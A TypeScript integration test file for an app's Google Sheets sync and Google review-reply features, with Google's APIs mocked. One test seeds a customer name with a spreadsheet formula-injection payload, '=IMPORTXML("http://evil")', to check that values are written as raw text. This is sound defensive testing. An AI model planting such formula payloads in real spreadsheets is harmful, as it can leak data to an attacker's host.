/**
 * Google Sheets and Google Business Profile (reviews), with Google's APIs mocked at the fetch level.
 */
import type { NestExpressApplication } from '@nestjs/platform-express';
import request from 'supertest';
import { config, runtime } from '../src/config';
import { DbService } from '../src/db/db.service';
import { JobsService } from '../src/jobs/jobs.service';
import { AiService } from '../src/ai/ai.service';
import { text } from '../src/ai/fake.provider';
import { SheetsService } from '../src/powers/sheets.service';
import { ReviewsService } from '../src/powers/reviews.service';
import { bootApp, onboard, upgrade } from './helpers';

const realFetch = global.fetch;
let calls: { method: string; url: string; body: any }[] = [];
let sheetGone = false;
let apiOff = false;
let replyRefused = false;
let made = 0;
let locations: any[] = [{ name: 'locations/11', title: 'Glow', storefrontAddress: { locality: 'Bengaluru' } }];
let reviews: any[] = [];
const SCOPE: Record<string, string> = { sheets: 'https://www.googleapis.com/auth/drive.file', gbp: 'https://www.googleapis.com/auth/business.manage', gmail: 'https://www.googleapis.com/auth/gmail.modify' };

function mock() {
  global.fetch = (async (input: any, init: any = {}) => {
    const url = String(input);
    if (!/googleapis\.com/.test(url)) return realFetch(input, init);
    const method = init.method ?? 'GET';
    const body = typeof init.body === 'string' ? JSON.parse(init.body) : init.body ? String(init.body) : undefined;
    calls.push({ method, url, body });
    const json = (d: unknown, status = 200) => new Response(JSON.stringify(d), { status });
    if (url.endsWith('/token')) {
      const code = new URLSearchParams(body).get('code')!;
      return json({ access_token: `access-${code}`, refresh_token: `refresh-${code}`, expires_in: 3600, scope: `openid email ${SCOPE[code]}` });
    }
    if (url.includes('/userinfo')) return json({ email: 'glow.owner@example.com' });
    if (url.includes('/revoke')) return json({});
    if (apiOff) return json({ error: { status: 'PERMISSION_DENIED', message: 'API has not been used in project' } }, 403);
    if (url === 'https://sheets.googleapis.com/v4/spreadsheets') return json({ spreadsheetId: `sheet-${++made}`, spreadsheetUrl: `https://docs.google.com/spreadsheets/d/sheet-${made}/edit` });
    if (url.includes('?fields=')) return sheetGone ? json({ error: { message: 'not found' } }, 404) : json({ spreadsheetId: `sheet-${made}`, spreadsheetUrl: `https://docs.google.com/spreadsheets/d/sheet-${made}/edit`, sheets: [{ properties: { title: 'Customers' } }, { properties: { title: 'Bookings' } }] });
    if (url.includes('sheets.googleapis.com')) return json({});
    if (url.endsWith('/v1/accounts')) return json({ accounts: [{ name: 'accounts/1' }] });
    if (url.includes('/accounts/1/locations?')) return json({ locations });
    if (url.endsWith('/reply')) return replyRefused ? json({ error: { message: 'no' } }, 400) : json({});
    if (url.includes('/reviews?')) return json({ reviews });
    return json({ error: 'not mocked' }, 500);
  }) as typeof fetch;
}

describe('Powers: Google Sheets and Google reviews', () => {
  let app: NestExpressApplication;
  let db: DbService;
  let jobs: JobsService;
  let S: Awaited<ReturnType<typeof onboard>>;
  const connect = async (type: string, code: string) => {
    const r = await S.api.post(`/powers/${type}/connect`).expect(201);
    const cb = await request(app.getHttpServer()).get('/powers/oauth/callback').query({ state: new URL(r.body.url).searchParams.get('state'), code }).expect(302);
    return new URL(cb.headers.location as string).searchParams.get('result');
  };
  const power = async (type: string) => (await S.api.get('/powers').expect(200)).body.find((p: any) => p.type === type);
  const written = (tab: string) => calls.filter((c) => c.url.endsWith('/values:batchUpdate')).at(-1)?.body.data.find((d: any) => d.range === `${tab}!A1`).values;
  const cards = () => db.withTenant(S.businessId, (tx) => tx.q(`SELECT * FROM approval_cards WHERE type = 'review_reply' AND status = 'pending' ORDER BY created_at`));

  beforeAll(async () => {
    mock();
    (config as any).googleClientId = 'test-client';
    (runtime as any).googleClientSecret = 'test-secret';
    app = await bootApp();
    db = app.get(DbService);
    jobs = app.get(JobsService);
    S = await onboard(app, 'salon', 'Glow');
    await upgrade(app, S.businessId);
  });
  afterAll(async () => {
    global.fetch = realFetch;
    delete process.env.GOOGLE_BUSINESS_PROFILE_ENABLED;
    await app.close();
  });
  beforeEach(() => {
    calls = [];
  });

  it('Sheets: says so when Google has not switched the API on, and connects nothing', async () => {
    apiOff = true;
    expect(await connect('google_sheets', 'sheets')).toBe('not_ready');
    apiOff = false;
    expect((await power('google_sheets')).connection).toBeNull();
  });

  it('Sheets: makes one sheet, copies customers as plain text, and writes only when something changed', async () => {
    await db.withTenant(S.businessId, async (tx) => {
      await tx.q(`INSERT INTO customers (name, phone) VALUES ('=IMPORTXML("http://evil")', '+919811100001')`);
      await tx.q(`INSERT INTO revenue_entries (source, mode, amount, entry_date) VALUES ('cash', 'cash', 850, '2026-12-20')`);
    });
    expect(await connect('google_sheets', 'sheets')).toBe('connected');
    await jobs.runDue(Date.now(), ['powers.sheets_sync']);
    expect(written('Customers')[0][0]).toBe('Name');
    expect(written('Customers')[1].slice(0, 2)).toEqual(['=IMPORTXML("http://evil")', '+919811100001']);
    expect(calls.find((c) => c.url.endsWith('/values:batchUpdate'))!.body.valueInputOption).toBe('RAW');
    expect(written('Sales')[1]).toEqual(['2026-12-20', 'Cash sale', '', '', 850, 850, 'paid', '']);
    expect(calls.some((c) => c.body?.requests?.[0].addSheet.properties.title === 'Sales')).toBe(true); // a missing tab is put back
    expect((await power('google_sheets')).connection.settings.url).toContain('docs.google.com');

    calls = [];
    await app.get(SheetsService).poll();
    expect(calls).toHaveLength(0);

    // Deleted by the owner: the next change starts a new sheet.
    sheetGone = true;
    await db.withTenant(S.businessId, (tx) => tx.q(`INSERT INTO customers (name, phone) VALUES ('Asha', '+919811100002')`));
    await app.get(SheetsService).poll();
    sheetGone = false;
    expect(written('Customers')).toHaveLength(3);
    expect((await power('google_sheets')).connection.settings.spreadsheetId).toBe('sheet-2');
  });

  it('disconnecting one Google Power keeps the others working', async () => {
    expect(await connect('gmail', 'gmail')).toBe('connected');
    calls = [];
    await S.api.delete(`/powers/${(await power('google_sheets')).connection.id}`).expect(200);
    expect(calls.some((c) => c.url.includes('/revoke'))).toBe(false); // it would sign Gmail out too
    await S.api.delete(`/powers/${(await power('gmail')).connection.id}`).expect(200);
    expect(calls.some((c) => c.url.includes('/revoke'))).toBe(true);
    // Reconnecting reuses the same sheet.
    expect(await connect('google_sheets', 'sheets')).toBe('connected');
    expect((await power('google_sheets')).connection.settings.spreadsheetId).toBe('sheet-2');
  });

  it('reviews stay "coming soon" until Google approves Orbit', async () => {
    expect((await power('google_business_profile')).available).toBe(false);
    expect((await S.api.post('/powers/google_business_profile/connect')).body.error.code).toBe('power_coming_soon');
    process.env.GOOGLE_BUSINESS_PROFILE_ENABLED = 'true';
    expect((await power('google_business_profile')).available).toBe(true);
    const all = locations;
    locations = [];
    expect(await connect('google_business_profile', 'gbp')).toBe('no_location');
    locations = all;
  });

  it('reviews: old ones come in quietly, a new one asks the owner, and only their OK posts the reply', async () => {
    const now = Date.now();
    const review = (id: string, starRating: string, days: number, comment: string, extra = {}) => ({ reviewId: id, reviewer: { displayName: `${id} Rao` }, starRating, comment, createTime: new Date(now - days * 86_400_000).toISOString(), ...extra });
    reviews = [review('Old', 'ONE', 400, 'Bad'), review('Happy', 'FIVE', 2, 'Great'), review('Done', 'ONE', 3, 'Meh', { reviewReply: { comment: 'Sorry', updateTime: new Date(now).toISOString() } }), review('Sad', 'TWO', 1, 'Waited 30 minutes')];
    const fake = app.get(AiService).fake!;
    fake.reset();
    fake.script = () => [text('Sorry about the wait, Sad.')];
    locations = [...locations, { name: 'locations/22', title: 'Glow 2' }];
    expect(await connect('google_business_profile', 'gbp')).toBe('connected');
    await jobs.runDue(now + 1000, ['powers.reviews_sync']);
    expect(calls.some((c) => c.url.includes('/reviews?'))).toBe(false); // two branches: the owner picks first
    await S.api.post('/reviews/location', { location: 'accounts/9/locations/9' }).expect(404);
    await S.api.post('/reviews/location', { location: 'accounts/1/locations/11' }).expect(201);
    await jobs.runDue(Date.now(), ['powers.reviews_sync']);
    let open = await cards();
    expect(open.map((c: any) => c.title.params.customer)).toEqual(['Sad']);
    expect(open[0].context).toMatchObject({ review: 'Waited 30 minutes', suggestedReply: 'Sorry about the wait, Sad.' });

    await S.api.post(`/bridge/cards/${open[0].id}/decide`, { option: 'post', value: 'Sorry about the wait. Please call us.' }).expect(201);
    expect(calls.some((c) => c.url.endsWith('/reply'))).toBe(false);
    await jobs.runDue(Date.now(), ['powers.review_reply']);
    const put = calls.filter((c) => c.url.endsWith('/reply'));
    expect(put).toHaveLength(1);
    expect(put[0]).toMatchObject({ method: 'PUT', url: 'https://mybusiness.googleapis.com/v4/accounts/1/locations/11/reviews/Sad/reply', body: { comment: 'Sorry about the wait. Please call us.' } });

    // A later happy review asks too; "Don't send" posts nothing. Nothing is imported twice.
    reviews = [review('Nila', 'FIVE', 0, 'Lovely'), ...reviews];
    expect(await app.get(ReviewsService).sync(S.businessId)).toBe(1);
    expect(await app.get(ReviewsService).sync(S.businessId)).toBe(0);
    open = await cards();
    expect(open[0].title.key).toBe('card.new_review');
    await S.api.post(`/bridge/cards/${open[0].id}/decide`, { option: 'no' }).expect(201);
    await jobs.runDue(Date.now(), ['powers.review_reply']);
    expect(calls.filter((c) => c.url.endsWith('/reply'))).toHaveLength(1);

    // With the AI down there is still a plain draft; a reply Google refuses is reported, not hidden.
    fake.script = () => { throw new Error('down'); };
    reviews = [review('Zoya', 'ONE', 0, 'Rude'), ...reviews];
    await app.get(ReviewsService).sync(S.businessId);
    open = await cards();
    expect(open[0].context.suggestedReply).toContain('Zoya');
    replyRefused = true;
    await S.api.post(`/bridge/cards/${open[0].id}/decide`, { option: 'post' }).expect(201);
    await jobs.runDue(Date.now(), ['powers.review_reply']);
    const notes = (await S.api.get('/notifications').expect(200)).body.items;
    expect(notes.some((n: any) => n.type === 'review_reply_failed')).toBe(true);
  });
});
